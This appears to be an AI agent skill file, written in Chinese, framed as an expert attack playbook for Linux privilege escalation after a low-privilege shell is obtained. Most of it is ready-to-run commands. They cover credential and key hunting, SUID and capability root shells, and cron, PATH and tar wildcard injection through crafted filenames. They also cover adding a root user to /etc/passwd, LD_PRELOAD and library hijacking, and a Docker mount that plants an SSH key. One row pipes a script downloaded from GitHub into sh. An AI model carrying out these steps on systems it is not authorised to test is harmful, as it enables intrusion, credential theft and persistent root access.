---
name: linux-privilege-escalation
description: >-
  Linux 提权——已有低权 shell，需经 SUID/SGID 二进制提至 root 时用。
category: system
layer: technique
tags: [technique, system, linux, privilege, escalation]
---

# 技能：Linux 权限提升 — 专家攻击剧本

> **加载判据**：专家级 Linux 提权技术。

## 1. 枚举检查清单

拿到 shell 后立即执行：

### 系统信息

```bash
uname -a                        # 内核版本
cat /etc/os-release             # 发行版及版本
cat /proc/version               # 内核编译信息
hostname && id && whoami        # 当前上下文
```

### Sudo 与 SUID/SGID

```bash
sudo -l                         # 我们能用 root 运行什么？
find / -perm -4000 -type f 2>/dev/null   # SUID 二进制
find / -perm -2000 -type f 2>/dev/null   # SGID 二进制
getcap -r / 2>/dev/null         # 带 capabilities 的文件
```

### Cron 与定时器

```bash
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
systemctl list-timers --all     # systemd 定时器
```

### 可写文件与目录

```bash
find / -writable -type f 2>/dev/null | grep -v proc
ls -la /etc/passwd /etc/shadow  # 检查权限
find / -perm -o+w -type d 2>/dev/null   # 全局可写目录
```

### 网络与服务

```bash
ss -tlnp                        # 监听服务
cat /proc/net/tcp               # 原始 TCP 连接
ps aux                          # 运行中的进程
env                             # 环境变量（凭据？）
```

### 凭据位置

```bash
cat ~/.bash_history
cat ~/.mysql_history
find / -name "*.conf" -o -name "*.cfg" -o -name "*.ini" 2>/dev/null | head -30
find / -name "id_rsa" -o -name "*.pem" -o -name "*.key" 2>/dev/null
```## 2. SUID/SGID 利用

### GTFOBins 方法论

1. 查找 SUID 二进制：`find / -perm -4000 -type f 2>/dev/null`
2. 将每个二进制与 [GTFOBins](https://gtfobins.github.io/) 交叉比对
3. 专门使用 "SUID" 一节——并非所有二进制滥用方式都适用于 SUID

### 速胜 SUID 提权

| 二进制 | 命令 |
|---|---|
| `bash` | `bash -p` |
| `find` | `find . -exec /bin/sh -p \; -quit` |
| `vim` | `vim -c ':!/bin/sh'` |
| `python` | `python -c 'import os; os.execl("/bin/sh","sh","-p")'` |
| `env` | `env /bin/sh -p` |
| `nmap`（旧版） | `nmap --interactive` → `!sh` |
| `awk` | `awk 'BEGIN {system("/bin/sh -p")}'` |
| `less` | `less /etc/passwd` → `!/bin/sh` |
| `cp` | 复制 `/etc/passwd`、添加 root 用户、再复制回去 |

### 共享库劫持（SUID 二进制）

```bash
ldd /usr/local/bin/suid_binary                    # 检查加载的库
strace /usr/local/bin/suid_binary 2>&1 | grep -i "open.*\.so"  # 查找加载路径

# 若它从可写目录加载 —— 注入 constructor：
gcc -shared -fPIC -o /writable/path/libevil.so evil.c
# evil.c: __attribute__((constructor)) → setuid(0); system("/bin/bash -p")
```## 3. CAPABILITIES 滥用

| Capability | 风险 | 利用 |
|---|---|---|
| `cap_setuid` | **严重** | `python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'` |
| `cap_dac_override` | **严重** | 无视权限读/写任意文件 |
| `cap_dac_read_search` | **高** | 读取任意文件 —— dump `/etc/shadow` |
| `cap_sys_admin` | **严重** | 挂载文件系统、BPF、namespace 操纵 |
| `cap_sys_ptrace` | **高** | 通过 ptrace 注入 root 进程 |
| `cap_net_raw` | **中** | 嗅探流量、ARP 欺骗 |
| `cap_net_bind_service` | **低** | 绑定特权端口（<1024） |
| `cap_fowner` | **高** | 更改任意文件的所有者 |

```bash
# 查找带 capabilities 的二进制
getcap -r / 2>/dev/null

# 示例：带 cap_setuid 的 python3
# /usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```## 4. CRON / 定时器滥用

### 可写的 Cron 脚本

```bash
# 查找以 root 运行的 cron 任务
cat /etc/crontab | grep root
ls -la /etc/cron.d/

# 若 root 拥有的 cron 运行一个当前用户可写的脚本：
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >> /writable/script.sh
# 等待 cron → /tmp/bash -p
```

### Cron 中的 PATH 劫持

```bash
# 若 crontab 中有：PATH=/home/user:/usr/local/bin:/usr/bin
# 且运行：* * * * * root backup.sh（无完整路径）
# 创建 /home/user/backup.sh：
echo '#!/bin/bash' > /home/user/backup.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /home/user/backup.sh
chmod +x /home/user/backup.sh
```

### 通配符注入（tar）

```bash
# 若 cron 运行：tar czf /backup/archive.tar.gz *
# 在目标目录中创建：
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > "--checkpoint=1"
# tar 将文件名解释为参数
```

### pspy — 无需 root 监控进程

```bash
# 上传 pspy64 或 pspy32 到目标
./pspy64
# 观察 cron 任务、服务和后台进程
```## 5. NFS NO_ROOT_SQUASH

```bash
# 在攻击者一侧：检查导出的共享
showmount -e TARGET_IP

# 若设置了 no_root_squash：
mount -t nfs TARGET_IP:/share /mnt/nfs
# 在攻击者机器上以 root 身份：
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash

# 在目标上：
/share/bash -p    # root shell
```## 6. 可写的 /etc/passwd 或 /etc/shadow

### 可写的 /etc/passwd

```bash
# 生成密码哈希
openssl passwd -1 -salt xyz password123
# → $1$xyz$...hash...

# 追加一个等价于 root 的用户
echo 'hacker:$1$xyz$hash:0:0::/root:/bin/bash' >> /etc/passwd

# 或将 root 的 'x' 替换为生成的哈希（若无 shadow 文件）
```

### 可写的 /etc/shadow

```bash
# 生成 SHA-512 哈希
mkpasswd -m sha-512 password123

# 替换 /etc/shadow 中 root 的哈希
```## 7. 配合 SUDO 的 LD_PRELOAD / LD_LIBRARY_PATH

```bash
# 若 sudo -l 显示：env_keep+=LD_PRELOAD 或 env_keep+=LD_LIBRARY_PATH
# 编译带 _init() 的 .so，调用 setresuid(0,0,0) + system("/bin/bash -p")
gcc -fPIC -shared -nostartfiles -o /tmp/pe.so /tmp/pe.c
sudo LD_PRELOAD=/tmp/pe.so /usr/bin/some_allowed_binary
```## 8. DOCKER 组 → ROOT

```bash
# 若当前用户在 docker 组中：
id    # 检查组中是否有 "docker"

# 挂载宿主机文件系统
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# 或添加 SSH key
docker run -v /root:/mnt --rm -it alpine sh -c \
  'echo "ssh-rsa AAAA..." >> /mnt/.ssh/authorized_keys'
```## 9. PYTHON / PERL / RUBY 库劫持

```bash
# Python：若 root 执行的脚本执行 "import somelib"
# 检查 python 路径顺序：
python3 -c 'import sys; print("\n".join(sys.path))'

# 将恶意模块放在排在最前的可写路径中：
cat > /writable/path/somelib.py << 'EOF'
import os
os.system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash")
EOF

# Perl：PERL5LIB / @INC 操纵
# Ruby：RUBYLIB / $LOAD_PATH 操纵
```## 10. 自动化工具

| 工具 | 用途 | 命令 |
|---|---|---|
| **LinPEAS** | 全面枚举 | `curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh \| sh` |
| **linux-exploit-suggester** | 内核漏洞建议 | `./linux-exploit-suggester.sh` |
| **pspy** | 监控进程（无需 root） | `./pspy64` |
| **LinEnum** | 旧式枚举 | `./LinEnum.sh -t` |
| **GTFOBins** | SUID/sudo/capability 滥用参考 | https://gtfobins.github.io/ |
## 11. 权限提升决策树

```
已获得低权限 shell
│
├── sudo -l 有条目？
│   ├── 匹配 GTFOBins？ → 直接利用
│   ├── env_keep 含 LD_PRELOAD？ → LD_PRELOAD 劫持（§7）
│   ├── 自定义脚本带 NOPASSWD？ → 审查脚本寻找注入点
│   └── 带密码的 (ALL)？ → 检查密码复用/哈希
│
├── 发现 SUID/SGID 二进制？
│   ├── GTFOBins 上的标准二进制？ → SUID 利用（§2）
│   ├── 自定义二进制？ → 逆向分析，检查库（strace/ltrace）
│   └── 从可写路径加载共享库？ → 库劫持（§2）
│
├── 二进制带 capabilities？
│   ├── cap_setuid？ → 直接 root（§3）
│   ├── cap_dac_override？ → 写 /etc/passwd（§6）
│   ├── cap_sys_admin？ → 挂载 / namespace 技巧
│   └── cap_sys_ptrace？ → 进程注入
│
├── 有以 root 运行的 cron 任务？
│   ├── 脚本可写？ → 注入 payload（§4）
│   ├── 缺少完整路径？ → PATH 劫持（§4）
│   └── 使用通配符？ → 通配符注入（§4）
│
├── 敏感文件可写？
│   ├── /etc/passwd 可写？ → 添加 root 用户（§6）
│   ├── /etc/shadow 可写？ → 替换 root 哈希（§6）
│   └── systemd unit 文件可写？ → 添加 ExecStartPre
│
├── 属于 Docker/LXD 组？
│   └── 是 → 挂载宿主机文件系统（§8）
│
├── NFS 共享带 no_root_squash？
│   └── 是 → 通过 NFS 放置 SUID 二进制（§5）
│
├── 内核版本过旧/未打补丁？
│   └── 查看 KERNEL_EXPLOITS_CHECKLIST.md
│
└── 以上都不行？
    ├── 运行 LinPEAS 做全面扫描
    ├── 检查密码复用（bash_history、配置文件）
    ├── 检查内部服务（127.0.0.1 监听）
    └── 用 pspy 监控进程寻找隐藏机会
```
